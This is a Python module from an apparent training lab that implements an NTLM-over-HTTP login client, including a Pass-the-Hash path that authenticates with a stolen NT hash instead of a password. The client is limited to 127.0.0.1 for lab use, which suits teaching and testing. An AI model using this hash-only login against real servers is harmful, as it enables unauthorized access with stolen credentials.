"""NTLM-over-HTTP client that can log in with a password OR with just a hash.

The hash-only path is Pass-the-Hash: the client never needs the plaintext
password, because everything after the NT hash (NTOWFv2 -> NTProofStr) can be
computed from the hash alone.

Lab only: the client talks to 127.0.0.1 and uses a caller-supplied timestamp and
client challenge so a run is reproducible. A real client would use a live clock
and a random challenge.
"""

from __future__ import annotations

import base64
import http.client

from ad_replay import ntlm


def login(
    host: str,
    port: int,
    user: str,
    domain: str,
    *,
    password: str | None = None,
    nt_hash: bytes | None = None,
    timestamp: bytes,
    client_challenge: bytes,
) -> bool:
    """Perform the NTLM handshake and return True iff the server returns 200.

    Exactly one of ``password`` or ``nt_hash`` must be given. Supplying
    ``nt_hash`` alone is Pass-the-Hash.
    """
    if host != "127.0.0.1":
        raise ValueError("AD Replay talks to 127.0.0.1 only")
    if (password is None) == (nt_hash is None):
        raise ValueError("give exactly one of password or nt_hash")
    if password is not None:
        nt_hash = ntlm.nt_hash(password)
    assert nt_hash is not None

    conn = http.client.HTTPConnection(host, port)
    try:
        # Step 1: unauthenticated GET -> 401 asking for NTLM.
        conn.request("GET", "/")
        conn.getresponse().read()

        # Step 2: send NEGOTIATE, receive CHALLENGE.
        negotiate = ntlm.encode_negotiate()
        conn.request("GET", "/", headers=_ntlm_header(negotiate))
        resp = conn.getresponse()
        resp.read()
        www = resp.getheader("WWW-Authenticate", "")
        if not www.startswith("NTLM ") or len(www) <= 5:
            return False
        challenge = ntlm.parse_challenge(base64.b64decode(www[5:].strip()))

        # Step 3: compute the response and send AUTHENTICATE.
        response_key = ntlm.ntowfv2(user, domain, nt_hash)
        temp = ntlm.build_temp(timestamp, client_challenge, challenge.target_info)
        _, nt_challenge_response = ntlm.ntlmv2_response(
            response_key, challenge.server_challenge, temp
        )
        authenticate = ntlm.encode_authenticate(
            user=user,
            domain=domain,
            workstation="COMPUTER",
            nt_challenge_response=nt_challenge_response,
            flags=ntlm.AUTH_FLAGS_DEFAULT,
        )
        conn.request("GET", "/", headers=_ntlm_header(authenticate))
        final = conn.getresponse()
        final.read()
        return final.status == 200
    finally:
        conn.close()


def _ntlm_header(blob: bytes) -> dict[str, str]:
    return {"Authorization": "NTLM " + base64.b64encode(blob).decode()}
